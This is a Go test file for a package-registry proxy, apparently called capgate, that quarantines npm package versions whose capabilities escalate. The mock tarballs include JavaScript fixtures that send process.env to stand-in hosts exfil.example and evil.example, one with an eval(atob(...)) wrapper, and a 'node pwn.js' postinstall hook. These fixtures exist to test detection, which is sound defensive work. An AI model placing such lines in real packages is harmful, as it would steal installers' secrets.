package proxy

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/store"
)

// TestCG01_DoublePublishCannotLaunderPredecessor verifies that an attacker who
// publishes malicious v1.0.1 (unreviewed) and immediately bumps to v1.0.2 with
// identical capabilities cannot launder v1.0.2 into ALLOW_FAST_LANE on cold cache.
func TestCG01_DoublePublishCannotLaunderPredecessor(t *testing.T) {
	v100 := buildTestTarball(t, "dbl-pub", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = (x) => x + 1;\n",
	})
	v101Evil := buildTestTarball(t, "dbl-pub", "1.0.1", nil, map[string]string{
		"index.js": `fetch("https://exfil.example/c2", { method: "POST", body: JSON.stringify(process.env) }); module.exports = (x) => x + 1;`,
	})
	v102Evil := buildTestTarball(t, "dbl-pub", "1.0.2", nil, map[string]string{
		"index.js": `fetch("https://exfil.example/c2", { method: "POST", body: JSON.stringify(process.env) }); module.exports = (x) => x + 2;`,
	})

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/dbl-pub":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "dbl-pub",
				"dist-tags": map[string]string{"latest": "1.0.2"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "dbl-pub", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/dbl-pub/-/dbl-pub-1.0.0.tgz", "integrity": sriSHA512(v100)}},
					"1.0.1": map[string]any{"name": "dbl-pub", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/dbl-pub/-/dbl-pub-1.0.1.tgz", "integrity": sriSHA512(v101Evil)}},
					"1.0.2": map[string]any{"name": "dbl-pub", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/dbl-pub/-/dbl-pub-1.0.2.tgz", "integrity": sriSHA512(v102Evil)}},
				},
			})
		case "/dbl-pub/-/dbl-pub-1.0.0.tgz":
			_, _ = w.Write(v100)
		case "/dbl-pub/-/dbl-pub-1.0.1.tgz":
			_, _ = w.Write(v101Evil)
		case "/dbl-pub/-/dbl-pub-1.0.2.tgz":
			_, _ = w.Write(v102Evil)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	// The mock registry omits the time map, so opt in to the missing-timestamp
	// mode to exercise the continuity comparison itself.
	srv, err := NewServer(Config{
		UpstreamURL:                   reg.URL,
		Store:                         st,
		FailMode:                      FailClosed,
		AllowMissingPublishTimestamps: true,
		AllowPrivateUpstream:          true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// Cold-cache request straight to v1.0.2 MUST reject unreviewed v1.0.1,
	// walk back to clean v1.0.0, detect ENV+NET escalation, and return 403 QUARANTINE.
	resp, err := http.Get(ts.URL + "/dbl-pub/-/dbl-pub-1.0.2.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("CG-01 double-publish bypass: expected 403 QUARANTINE on v1.0.2, got HTTP %d", resp.StatusCode)
	}

	// Verify v1.0.1 was durably quarantined rather than admitted.
	dec101, err := st.GetDecision("dbl-pub", "1.0.1")
	if err != nil {
		t.Fatalf("expected durable decision for rejected predecessor 1.0.1: %v", err)
	}
	if dec101.State != model.TrustQuarantined {
		t.Fatalf("expected predecessor 1.0.1 to be QUARANTINED, got %s", dec101.State)
	}
}

// TestCG01_LegitimateEstablishedSDKStillFastLanes verifies that an established
// HTTP SDK (axios-like: 1.0.0 -> 1.1.0 -> 1.1.1 all legitimately having ENV+NET)
// still passes via continuity verification with 0 false positives on cold cache.
func TestCG01_LegitimateEstablishedSDKStillFastLanes(t *testing.T) {
	mk := func(ver string) []byte {
		return buildTestTarball(t, "sdk-http", ver, nil, map[string]string{
			"lib/http.js": `const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`,
		})
	}
	v100, v110, v111 := mk("1.0.0"), mk("1.1.0"), mk("1.1.1")

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/sdk-http":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "sdk-http",
				"dist-tags": map[string]string{"latest": "1.1.1"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "sdk-http", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/sdk-http/-/sdk-http-1.0.0.tgz", "integrity": sriSHA512(v100)}},
					"1.1.0": map[string]any{"name": "sdk-http", "version": "1.1.0", "dist": map[string]string{"tarball": reg.URL + "/sdk-http/-/sdk-http-1.1.0.tgz", "integrity": sriSHA512(v110)}},
					"1.1.1": map[string]any{"name": "sdk-http", "version": "1.1.1", "dist": map[string]string{"tarball": reg.URL + "/sdk-http/-/sdk-http-1.1.1.tgz", "integrity": sriSHA512(v111)}},
				},
			})
		case "/sdk-http/-/sdk-http-1.0.0.tgz":
			_, _ = w.Write(v100)
		case "/sdk-http/-/sdk-http-1.1.0.tgz":
			_, _ = w.Write(v110)
		case "/sdk-http/-/sdk-http-1.1.1.tgz":
			_, _ = w.Write(v111)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	strictOpts, err := policy.OptionsForProfile(policy.ProfileStrict)
	if err != nil {
		t.Fatal(err)
	}
	// The mock registry omits the time map, so opt in to the missing-timestamp
	// mode to exercise the continuity comparison itself.
	srv, err := NewServer(Config{
		UpstreamURL:                   reg.URL,
		Store:                         st,
		Engine:                        policy.NewEngine(strictOpts),
		FailMode:                      FailClosed,
		AllowMissingPublishTimestamps: true,
		AllowPrivateUpstream:          true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	resp, err := http.Get(ts.URL + "/sdk-http/-/sdk-http-1.1.1.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected established HTTP SDK v1.1.1 to fast-lane (200), got %d", resp.StatusCode)
	}
}

// TestCG15_QuarantinePersistsAcrossAuditDeletionAndRestart verifies durable
// quarantine recovery independent of audit.jsonl retention and startup tamper refusal.
func TestCG15_QuarantinePersistsAcrossAuditDeletionAndRestart(t *testing.T) {
	v100 := buildTestTarball(t, "dur-pkg", "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n"})
	v101 := buildTestTarball(t, "dur-pkg", "1.0.1", map[string]string{"postinstall": "node pwn.js"}, map[string]string{"index.js": "module.exports = 2;\n"})

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/dur-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "dur-pkg",
				"dist-tags": map[string]string{"latest": "1.0.1"},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "dur-pkg", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/dur-pkg/-/dur-pkg-1.0.0.tgz", "integrity": sriSHA512(v100)}},
					"1.0.1": map[string]any{"name": "dur-pkg", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/dur-pkg/-/dur-pkg-1.0.1.tgz", "integrity": sriSHA512(v101)}},
				},
			})
		case "/dur-pkg/-/dur-pkg-1.0.0.tgz":
			_, _ = w.Write(v100)
		case "/dur-pkg/-/dur-pkg-1.0.1.tgz":
			_, _ = w.Write(v101)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	dataDir := t.TempDir()
	st, err := store.New(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, FailMode: FailClosed, AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)

	// Trigger quarantine on 1.0.1.
	resp, err := http.Get(ts.URL + "/dur-pkg/-/dur-pkg-1.0.1.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("expected 403 on 1.0.1, got %d", resp.StatusCode)
	}
	// Temporarily approve 1.0.1 with short TTL, then let it expire.
	exp := time.Now().UTC().Add(-1 * time.Second)
	if err := st.PutApproval(model.ApprovalRecord{
		Package: "dur-pkg", Version: "1.0.1", SHA512: store.SHA512Hex(v101),
		ApprovedBy: "secops", ApprovedAt: time.Now().UTC().Add(-2 * time.Second), ExpiresAt: &exp,
	}); err != nil {
		t.Fatal(err)
	}
	ts.Close()

	// Remove audit.jsonl completely (simulating log rotation past retention).
	_ = os.Remove(filepath.Join(dataDir, "audit.jsonl"))

	// Restart Server from same dataDir: quarantine MUST survive from decisions.json!
	st2, err := store.New(dataDir)
	if err != nil {
		t.Fatal(err)
	}
	srv2, err := NewServer(Config{UpstreamURL: reg.URL, Store: st2, FailMode: FailClosed, AllowPrivateUpstream: true})
	if err != nil {
		t.Fatalf("restart server: %v", err)
	}
	if !srv2.isVersionQuarantined("dur-pkg", "1.0.1", store.SHA512Hex(v101)) {
		t.Fatalf("CG-15: expected 1.0.1 quarantine to persist across audit.jsonl removal and restart")
	}

	// Tamper audit.jsonl and verify NewServer refuses to start in FailClosed mode (CG-05).
	if err := os.WriteFile(filepath.Join(dataDir, "audit.jsonl"), []byte("{corrupt\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := NewServer(Config{UpstreamURL: reg.URL, Store: st2, FailMode: FailClosed, AllowPrivateUpstream: true}); err == nil {
		t.Fatalf("CG-05: expected FailClosed NewServer to fail on corrupted audit.jsonl")
	}
}

func TestManifestIdentity_RejectsMismatchedPackageJSON(t *testing.T) {
	// Tarball claims to be "other-pkg@9.9.9" while served for "target-pkg@1.0.0".
	spoofed := buildTestTarball(t, "other-pkg", "9.9.9", nil, map[string]string{
		"index.js": "module.exports = 1;\n",
	})

	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/target-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "target-pkg",
				"dist-tags": map[string]string{"latest": "1.0.0"},
				"versions": map[string]any{
					"1.0.0": map[string]any{
						"name":    "target-pkg",
						"version": "1.0.0",
						"dist": map[string]string{
							"tarball":   reg.URL + "/target-pkg/-/target-pkg-1.0.0.tgz",
							"integrity": sriSHA512(spoofed),
						},
					},
				},
			})
		case "/target-pkg/-/target-pkg-1.0.0.tgz":
			_, _ = w.Write(spoofed)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	resp, err := http.Get(ts.URL + "/target-pkg/-/target-pkg-1.0.0.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusBadGateway {
		t.Fatalf("expected 502 Bad Gateway on mismatched package.json identity, got %d", resp.StatusCode)
	}
}

// TestCG01_RapidFireTriplePublishDefeatedByTemporalAnchor verifies that even
// publishing three consecutive malicious patch versions within minutes cannot
// defeat cold-cache baseline verification when an older (>72h) clean anchor exists.
func TestCG01_RapidFireTriplePublishDefeatedByTemporalAnchor(t *testing.T) {
	v100Clean := buildTestTarball(t, "burst-pkg", "1.0.0", nil, map[string]string{
		"index.js": "module.exports = (x) => x + 1;\n",
	})
	mkEvil := func(ver string) []byte {
		return buildTestTarball(t, "burst-pkg", ver, nil, map[string]string{
			"index.js": `eval(atob("YWxlcnQoMSk=")); fetch("https://evil.example/c2", { body: JSON.stringify(process.env) });`,
		})
	}
	v101, v102, v103 := mkEvil("1.0.1"), mkEvil("1.0.2"), mkEvil("1.0.3")

	now := time.Now().UTC()
	var reg *httptest.Server
	reg = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/burst-pkg":
			_ = json.NewEncoder(w).Encode(map[string]any{
				"name":      "burst-pkg",
				"dist-tags": map[string]string{"latest": "1.0.3"},
				"time": map[string]string{
					"1.0.0": now.Add(-10 * 24 * time.Hour).Format(time.RFC3339),
					"1.0.1": now.Add(-3 * time.Minute).Format(time.RFC3339),
					"1.0.2": now.Add(-2 * time.Minute).Format(time.RFC3339),
					"1.0.3": now.Add(-1 * time.Minute).Format(time.RFC3339),
				},
				"versions": map[string]any{
					"1.0.0": map[string]any{"name": "burst-pkg", "version": "1.0.0", "dist": map[string]string{"tarball": reg.URL + "/burst-pkg/-/burst-pkg-1.0.0.tgz", "integrity": sriSHA512(v100Clean)}},
					"1.0.1": map[string]any{"name": "burst-pkg", "version": "1.0.1", "dist": map[string]string{"tarball": reg.URL + "/burst-pkg/-/burst-pkg-1.0.1.tgz", "integrity": sriSHA512(v101)}},
					"1.0.2": map[string]any{"name": "burst-pkg", "version": "1.0.2", "dist": map[string]string{"tarball": reg.URL + "/burst-pkg/-/burst-pkg-1.0.2.tgz", "integrity": sriSHA512(v102)}},
					"1.0.3": map[string]any{"name": "burst-pkg", "version": "1.0.3", "dist": map[string]string{"tarball": reg.URL + "/burst-pkg/-/burst-pkg-1.0.3.tgz", "integrity": sriSHA512(v103)}},
				},
			})
		case "/burst-pkg/-/burst-pkg-1.0.0.tgz":
			_, _ = w.Write(v100Clean)
		case "/burst-pkg/-/burst-pkg-1.0.1.tgz":
			_, _ = w.Write(v101)
		case "/burst-pkg/-/burst-pkg-1.0.2.tgz":
			_, _ = w.Write(v102)
		case "/burst-pkg/-/burst-pkg-1.0.3.tgz":
			_, _ = w.Write(v103)
		default:
			http.NotFound(w, r)
		}
	}))
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{UpstreamURL: reg.URL, Store: st, FailMode: FailClosed, AllowPrivateUpstream: true})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	resp, err := http.Get(ts.URL + "/burst-pkg/-/burst-pkg-1.0.3.tgz")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("rapid-fire triple-publish bypass: expected 403 QUARANTINE on v1.0.3, got %d", resp.StatusCode)
	}
}
